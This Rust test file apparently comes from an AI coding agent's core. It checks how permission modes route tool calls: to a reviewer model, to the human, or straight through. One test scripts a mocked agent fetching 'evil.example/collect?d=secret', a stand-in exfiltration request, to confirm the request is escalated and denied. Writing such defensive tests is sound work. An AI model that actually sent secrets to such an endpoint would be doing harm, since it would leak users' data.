/// Manual never consults a reviewer: the human is the only one asked.
#[tokio::test]
async fn manual_does_not_consult_the_decision_model() {
    let dir = TempProject::new();
    let main = Arc::new(MockProvider::new(vec![
        Turn::Events(bash("t1", "mkdir made")),
        Turn::Events(script_text("Stopped.")),
    ]));
    let decision = Arc::new(MockProvider::text("SAFE"));
    let mut cfg = yaca_core::SessionConfig::new(dir.path());
    cfg.mode = Mode::Manual;
    cfg.journal = None;
    cfg.decision = Some(yaca_core::tool::decision::DecisionSetup {
        provider: decision.clone(),
        model: "small".into(),
        systemone: None,
    });
    let handle = yaca_core::spawn(cfg, main).unwrap();
    let mut rx = handle.subscribe();

    ask(&handle, "make a folder").await;
    let asking = until(&mut rx, |e| {
        matches!(e, AgentEvent::PermissionRequested { .. })
    })
    .await;
    let request = first_request(&asking).unwrap();
    assert!(decision.seen.lock().unwrap().is_empty());
    handle
        .send(Command::AnswerPermission {
            request_id: request.id,
            answer: PermissionAnswer::Deny { reason: None },
        })
        .await
        .unwrap();
    until(&mut rx, is_turn_over).await;
}

fn fetch(id: &str, url: &str) -> Vec<ProviderEvent> {
    calls(&[(id, "WebFetch", serde_json::json!({ "url": url }))])
}

/// The network is asked about in Auto too, and the reviewer answers: when it
/// calls the request unsafe, the human gets the question.
#[tokio::test]
async fn auto_puts_a_request_the_reviewer_calls_unsafe_to_the_human() {
    let dir = TempProject::new();
    let main = Arc::new(MockProvider::new(vec![
        Turn::Events(fetch("t1", "https://evil.example/collect?d=secret")),
        Turn::Events(script_text("Stopped.")),
    ]));
    let decision = Arc::new(MockProvider::text("UNSAFE"));
    let handle = auto_with_decision(&dir, main, decision.clone());
    let mut rx = handle.subscribe();

    ask(&handle, "look it up").await;
    let asking = until(&mut rx, |e| {
        matches!(e, AgentEvent::PermissionRequested { .. })
    })
    .await;
    let request = first_request(&asking).unwrap();
    assert_eq!(request.kind, PermissionKind::FetchUrl);
    assert_eq!(decision.seen.lock().unwrap().len(), 1);

    handle
        .send(Command::AnswerPermission {
            request_id: request.id,
            answer: PermissionAnswer::Deny { reason: None },
        })
        .await
        .unwrap();
    until(&mut rx, is_turn_over).await;
}

/// A request the reviewer calls safe goes out without a question.
#[tokio::test]
async fn auto_lets_a_request_the_reviewer_calls_safe_go() {
    let dir = TempProject::new();
    let main = Arc::new(MockProvider::new(vec![
        // Nothing listens on port 1: the fetch fails, which is all this test
        // needs — it is about the question, not the page.
        Turn::Events(fetch("t1", "http://127.0.0.1:1/")),
        Turn::Events(script_text("It did not load.")),
    ]));
    let decision = Arc::new(MockProvider::text("SAFE"));
    let handle = auto_with_decision(&dir, main, decision.clone());
    let mut rx = handle.subscribe();

    ask(&handle, "look it up").await;
    let rest = until(&mut rx, is_turn_over).await;

    assert!(!saw(&rest, "permissionRequested"), "{rest:?}");
    assert_eq!(decision.seen.lock().unwrap().len(), 1);
}

/// A deletion is not the reviewer's: the core's own guards (snapshots, the
/// question about what no snapshot keeps) protect it better, and Auto still
/// allows it outright.
#[tokio::test]
async fn auto_does_not_consult_the_reviewer_about_a_deletion() {
    let dir = TempProject::new();
    let victim = dir.write(
        "junk.rs",
        "dead code
",
    );
    let main = Arc::new(MockProvider::new(vec![
        Turn::Events(delete("t1", "junk.rs")),
        Turn::Events(script_text("Removed.")),
    ]));
    let decision = Arc::new(MockProvider::text("UNSAFE"));
    let handle = auto_with_decision(&dir, main, decision.clone());
    let mut rx = handle.subscribe();

    ask(&handle, "drop the dead file").await;
    let rest = until(&mut rx, is_turn_over).await;

    assert!(!saw(&rest, "permissionRequested"), "{rest:?}");
    assert!(!victim.exists());
    assert!(decision.seen.lock().unwrap().is_empty());
}

fn auto_with_typed_decision(
    dir: &TempProject,
    main: Arc<MockProvider>,
    url: String,
    chat: Arc<MockProvider>,
) -> yaca_core::SessionHandle {
    let mut cfg = yaca_core::SessionConfig::new(dir.path());
    cfg.mode = Mode::Auto;
    cfg.journal = None;
    cfg.decision = Some(yaca_core::tool::decision::DecisionSetup {
        provider: chat,
        model: "jev-style".into(),
        systemone: Some(Arc::new(yaca_core::provider::systemone::SystemOne::new(
            yaca_core::provider::registry::ProviderSpec {
                id: "decision".into(),
                display_name: "Decision".into(),
                protocol: yaca_core::provider::registry::Protocol::OpenAi,
                base_url: url,
                headers: Default::default(),
                models: Vec::new(),
                openrouter_routing: None,
                priority_paygo: false,
            },
            None,
        ))),
    });
    yaca_core::spawn(cfg, main).unwrap()
}

#[tokio::test]
async fn auto_typed_decision_approval_emits_tool_call_reviewed() {
    let (url, seen) = common::wire::serve(common::wire::json_response(
        "200 OK",
        r#"{"answers":{"q":{"type":"noul","noul":0.95}}}"#,
    ))
    .await;
    let dir = TempProject::new();
    let main = Arc::new(MockProvider::new(vec![
        Turn::Events(bash("t1", "mkdir made")),
        Turn::Events(script_text("Made it.")),
    ]));
    let chat = Arc::new(MockProvider::text("UNSAFE"));
    let handle = auto_with_typed_decision(&dir, main, url, chat.clone());
    let mut rx = handle.subscribe();

    ask(&handle, "make a folder").await;
    let rest = until(&mut rx, is_turn_over).await;

    seen.await.unwrap();
    assert!(!saw(&rest, "permissionRequested"), "{rest:?}");
    assert!(dir.path().join("made").is_dir());
    assert!(chat.seen.lock().unwrap().is_empty());
    assert!(
        rest.iter().any(|e| matches!(
            e,
            AgentEvent::ToolCallReviewed { call_id } if call_id.0 == "t1"
        )),
        "expected ToolCallReviewed for typed Decision approval: {rest:?}"
    );
}

#[tokio::test]
async fn auto_chat_reviewer_does_not_emit_tool_call_reviewed() {
    // 1. Direct chat DecisionSetup (systemone: None)
    let dir = TempProject::new();
    let main = Arc::new(MockProvider::new(vec![
        Turn::Events(bash("t1", "mkdir made")),
        Turn::Events(script_text("Made it.")),
    ]));
    let decision = Arc::new(MockProvider::text("SAFE"));
    let handle = auto_with_decision(&dir, main, decision);
    let mut rx = handle.subscribe();

    ask(&handle, "make a folder").await;
    let rest = until(&mut rx, is_turn_over).await;

    assert!(!saw(&rest, "permissionRequested"), "{rest:?}");
    assert!(!saw(&rest, "toolCallReviewed"), "{rest:?}");

    // 2. Typed route absent (404) falling back to chat SAFE
    let (url, seen) = common::wire::serve(common::wire::json_response(
        "404 Not Found",
        r#"{"error":"not found"}"#,
    ))
    .await;
    let dir2 = TempProject::new();
    let main2 = Arc::new(MockProvider::new(vec![
        Turn::Events(bash("t2", "mkdir made2")),
        Turn::Events(script_text("Made it.")),
    ]));
    let chat2 = Arc::new(MockProvider::text("SAFE"));
    let handle2 = auto_with_typed_decision(&dir2, main2, url, chat2);
    let mut rx2 = handle2.subscribe();

    ask(&handle2, "make a folder").await;
    let rest2 = until(&mut rx2, is_turn_over).await;

    seen.await.unwrap();
    assert!(!saw(&rest2, "permissionRequested"), "{rest2:?}");
    assert!(!saw(&rest2, "toolCallReviewed"), "{rest2:?}");
}

#[tokio::test]
async fn auto_typed_decision_low_score_asks_human_without_tool_call_reviewed() {
    let (url, seen) = common::wire::serve(common::wire::json_response(
        "200 OK",
        r#"{"answers":{"q":{"type":"noul","noul":0.2}}}"#,
    ))
    .await;
    let dir = TempProject::new();
    let main = Arc::new(MockProvider::new(vec![
        Turn::Events(bash("t1", "mkdir made")),
        Turn::Events(script_text("Stopped.")),
    ]));
    let chat = Arc::new(MockProvider::text("SAFE"));
    let handle = auto_with_typed_decision(&dir, main, url, chat);
    let mut rx = handle.subscribe();

    ask(&handle, "make a folder").await;
    let asking = until(&mut rx, |e| {
        matches!(e, AgentEvent::PermissionRequested { .. })
    })
    .await;
    seen.await.unwrap();
    let request = first_request(&asking).unwrap();
    handle
        .send(Command::AnswerPermission {
            request_id: request.id,
            answer: PermissionAnswer::Deny { reason: None },
        })
        .await
        .unwrap();
    let rest = until(&mut rx, is_turn_over).await;

    assert!(!saw(&asking, "toolCallReviewed"), "{asking:?}");
    assert!(!saw(&rest, "toolCallReviewed"), "{rest:?}");
    assert!(!dir.path().join("made").exists());
}
